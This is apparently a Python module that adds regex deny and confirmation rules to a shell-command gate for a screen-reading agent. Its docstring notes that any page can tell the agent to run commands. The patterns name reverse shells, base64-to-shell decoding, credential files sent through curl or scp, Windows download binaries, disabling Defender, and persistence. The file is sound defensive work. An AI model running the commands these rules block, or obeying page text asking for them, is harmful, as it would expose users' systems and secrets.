"""Shell rules the deny regexes in gate.py leave out.

gate.DENY_TEXT and gate.WINDOWS_DENY_TEXT stop the best-known one-liners
(`curl x | sh`, `rm -rf`, `iex`, `del /s`). An agent that reads the screen
can be told by any page to run something else, so this layer adds:

- DENY: attack primitives with no everyday use in an agent's typing:
  reverse shells, decoding into a shell, credential files handed to a
  network tool, `rm` with its -r and -f flags split, and the Windows
  "living off the land" binaries (certutil, mshta, bitsadmin, regsvr32,
  rundll32 with a script URL), turning off or excluding Defender, adding a
  user or an administrator, and logon persistence (Run keys, scheduled
  tasks).
- CONFIRM: commands that run code or send files, which have real uses but
  must never run because a page said so: inline interpreters (`python -c`,
  `osascript -e`, `powershell -c`, `sh -c`, `cmd /c`), a download saved to a
  file, uploads (`curl -F/-d @file`, `-T`, scp, rsync, sftp to a host),
  `find -delete`/`-exec rm`, `chmod +x`, and an execution policy bypass.

Both are checked on the raw text and on gate.normalize_for_deny's form
(quotes and escapes taken out, Unicode folded), on every platform: a
Windows binary named on a Mac does nothing, so denying it costs nothing.
These rules live apart from DENY_TEXT so the Rust gate's parity fixture for
DENY_TEXT stays as it is; clients/brain/gate follows them in its own change.
"""

from __future__ import annotations

import re

_NL = r"[^\r\n]"  # stays on one line
_CMD = r"[^\r\n;&|]"  # stays inside one command
_SH = r"(?:(?:ba|z|da|k|a)?sh|fish)\b"
_NET = r"(?:curl|wget|scp|rsync|sftp|nc|ncat|ftp|iwr|invoke-webrequest|irm|invoke-restmethod)(?:\.exe)?\b"
_CRED = (
    r"(?:\.ssh[\\/]|\bid_(?:rsa|dsa|ecdsa|ed25519)\b|\.aws[\\/]credentials|\.netrc\b|\.kube[\\/]config"
    r"|\.git-credentials|login data|cookies\.sqlite|\bkeychain\b|\.gnupg[\\/]|wallet\.dat)"
)

_DENY_PARTS = {
    # rm with -r and -f as separate flags, or spelled out.
    "rm -r -f": (
        rf"\brm\s+(?:{_CMD}*?\s)?-[a-z]*r[a-z]*\s+(?:{_CMD}*?\s)?-[a-z]*f"
        rf"|\brm\s+(?:{_CMD}*?\s)?-[a-z]*f[a-z]*\s+(?:{_CMD}*?\s)?-[a-z]*r"
        r"|\brm\s+[^\r\n;&|]*--recursive\b[^\r\n;&|]*--force\b|\brm\s+[^\r\n;&|]*--force\b[^\r\n;&|]*--recursive\b"
    ),
    "reverse shell": (
        r"/dev/(?:tcp|udp)/"
        rf"|\b(?:nc|ncat|netcat)(?:\.exe)?\b{_CMD}*?\s-[a-z]*[ec]\b"
        rf"|\bsocat\b{_CMD}*?\bexec:"
    ),
    "decodes into a shell": (
        rf"\bbase64\s+(?:{_NL}*?\s)?(?:-d|--decode|-D)\b{_NL}*?\|\s*(?:sudo\s+)?{_SH}"
        rf"|\bxxd\s+-r\b{_NL}*?\|\s*(?:sudo\s+)?{_SH}"
    ),
    # A network tool and a credential file on one line, in either order
    # (`curl -F f=@~/.ssh/id_rsa x`, `cat ~/.aws/credentials | curl -d @- x`).
    "sends credential files": (
        rf"\b{_NET}{_NL}*?{_CRED}"
        rf"|{_CRED}{_NL}*?\|{_NL}*?\b{_NET}"
    ),
    "Windows download or script binary": (
        r"\bcertutil(?:\.exe)?\b[^\r\n]*?\s[-/](?:urlcache|decode|decodehex|encode|verifyctl)\b"
        r"|\bmshta(?:\.exe)?\s+[\"']?(?:https?|javascript|vbscript|about):"
        r"|\bbitsadmin(?:\.exe)?\b[^\r\n]*?/(?:transfer|addfile|create|setnotifycmdline)\b"
        r"|\bstart-bitstransfer\b"
        r"|\bregsvr32(?:\.exe)?\b[^\r\n]*?/i:\s*[\"']?(?:https?|ftp)"
        r"|\brundll32(?:\.exe)?\b[^\r\n]*?(?:javascript:|vbscript:|url\.dll|advpack\.dll|zipfldr\.dll|pcwutl\.dll)"
        r"|\bwmic(?:\.exe)?\b[^\r\n]*?\bprocess\s+call\s+create\b"
        r"|\bmsiexec(?:\.exe)?\b[^\r\n]*?/[iq][^\r\n]*?https?:"
        r"|\binstallutil(?:\.exe)?\s+(?:/\S+\s+)*\S+\.(?:dll|exe)\b|\bmsbuild(?:\.exe)?\b[^\r\n]*?https?:"
    ),
    "turns off Windows protection": (
        r"\bset-mppreference\b[^\r\n]*?-disable"
        r"|\badd-mppreference\b[^\r\n]*?-exclusion"
        r"|\bnetsh\s+(?:adv)?firewall\b[^\r\n]*?\b(?:off|disable)\b"
        r"|\bwevtutil(?:\.exe)?\s+(?:cl|clear-log)\b"
        r"|\bclear-eventlog\b"
        r"|\bset-executionpolicy\s+(?:-\w+\s+)*(?:unrestricted|bypass)\b"
        r"|\breg(?:\.exe)?\s+add\b[^\r\n]*?\\(?:windows defender|policies\\microsoft\\windows defender)\b"
        r"|\bspctl\s+--master-disable\b"
    ),
    "adds a user or an administrator": (
        r"\bnet(?:1)?(?:\.exe)?\s+user\b[^\r\n]*?\s/add\b"
        r"|\bnet(?:1)?(?:\.exe)?\s+localgroup\s+[\"']?administrators[\"']?\b[^\r\n]*?\s/add\b"
        r"|\bnew-localuser\b|\badd-localgroupmember\b[^\r\n]*?administrators"
        r"|\bdscl\s+\.\s+-(?:create|append)\b[^\r\n]*?\b(?:users|admin)\b"
        r"|\buseradd\s+(?:-\S+\s+)*[a-z_][\w-]*\s*(?:$|[;&|])|\busermod\s+(?:-\w+\s+)*-a?g\s*(?:sudo|wheel|admin)\b"
    ),
    "starts at logon": (
        r"\breg(?:\.exe)?\s+add\b[^\r\n]*?\\currentversion\\(?:run|runonce|winlogon)\b"
        r"|\bnew-itemproperty\b[^\r\n]*?\\currentversion\\(?:run|runonce)\b"
        r"|\bschtasks(?:\.exe)?\s+/create\b"
        r"|\bregister-scheduledtask\b"
        r"|\blaunchctl\s+(?:load|bootstrap)\b"
        r"|\bcrontab\s+-e\b|\|\s*crontab\s+-(?=\s|$)"
    ),
}

_CONFIRM_PARTS = {
    "runs inline code": (
        r"\b(?:python[0-9.]*|py|perl[0-9.]*|ruby|node(?:js)?|php[0-9.]*)(?:\.exe)?\s+(?:-[a-z0-9]+\s+)*-[a-z]*[ce]\b"
        r"|\bosascript\s+(?:-\w+\s+)*-e\b"
        r"|\b(?:powershell|pwsh)(?:\.exe)?\b[^\r\n]*?\s-(?:c|command|e|ec|enc|encodedcommand|f|file)\b"
        rf"|\b{_SH}\s+(?:-\w+\s+)*-[a-z]*c\b"
        r"|\bcmd(?:\.exe)?\s+/[ck]\b"
        r"|\b(?:wscript|cscript)(?:\.exe)?\b"
    ),
    "saves a download to a file": (
        # -o/-O to a file; `-O-`, `-o -` and `--output -` write to the screen.
        r"\b(?:curl|wget)(?:\.exe)?\b[^\r\n]*?"
        r"(?:\s-[a-z]*o\b(?!-)(?!\s+-(?:\s|$))|\s-o(?=[^\s-])|--output(?:-document)?(?:\s+|=)(?!-(?:\s|$))|\s>)"
        r"|\b(?:iwr|invoke-webrequest|irm|invoke-restmethod|wget|curl)\b[^\r\n]*?-outfile\b"
        r"|\(new-object\s+(?:system\.)?net\.webclient\)\.downloadfile\b"
    ),
    "sends files": (
        r"\bcurl(?:\.exe)?\b[^\r\n]*?(?:\s-[a-z]*[fdt]\s*[\"']?(?:[\w.-]+=)?@|\s--data(?:-binary|-raw|-urlencode)?[\s=][\"']?@"
        r"|\s--form[\s=]|\s-t\s|\s--upload-file\b)"
        r"|\b(?:scp|rsync|sftp)\b[^\r\n]*?\s[\w.-]+@?[\w.-]*:"
        r"|\b(?:iwr|invoke-webrequest|irm|invoke-restmethod)\b[^\r\n]*?-(?:infile|method\s+(?:post|put))\b"
    ),
    "deletes files by search": r"\bfind\b[^\r\n]*?\s(?:-delete\b|-exec\s+(?:sudo\s+)?(?:rm|shred|unlink)\b)",
    "makes a file executable": r"\bchmod\s+(?:-\w+\s+)*(?:[ugoa]*\+[rwx]*x|[0-7]?[0-7][1357][0-7]?[0-7]?\b)",
    "bypasses the script policy": r"\s-(?:ep|exec|executionpolicy)\s+(?:bypass|unrestricted)\b",
}

_FLAGS = re.I | re.M


def _compile(parts: dict[str, str]) -> list[tuple[str, re.Pattern[str]]]:
    return [(why, re.compile(rx, _FLAGS)) for why, rx in parts.items()]


DENY = _compile(_DENY_PARTS)
CONFIRM = _compile(_CONFIRM_PARTS)


def _forms(text: str, normalized: str | None) -> tuple[str, ...]:
    return (text,) if normalized is None or normalized == text else (text, normalized)


def deny_reason(text: str, normalized: str | None = None) -> str | None:
    """Why this text is denied, or None. `normalized`: gate.normalize_for_deny(text)."""
    for form in _forms(text, normalized):
        for why, rx in DENY:
            if rx.search(form):
                return why
    return None


def confirm_reason(text: str, normalized: str | None = None) -> str | None:
    """Why this text asks first, or None."""
    for form in _forms(text, normalized):
        for why, rx in CONFIRM:
            if rx.search(form):
                return why
    return None
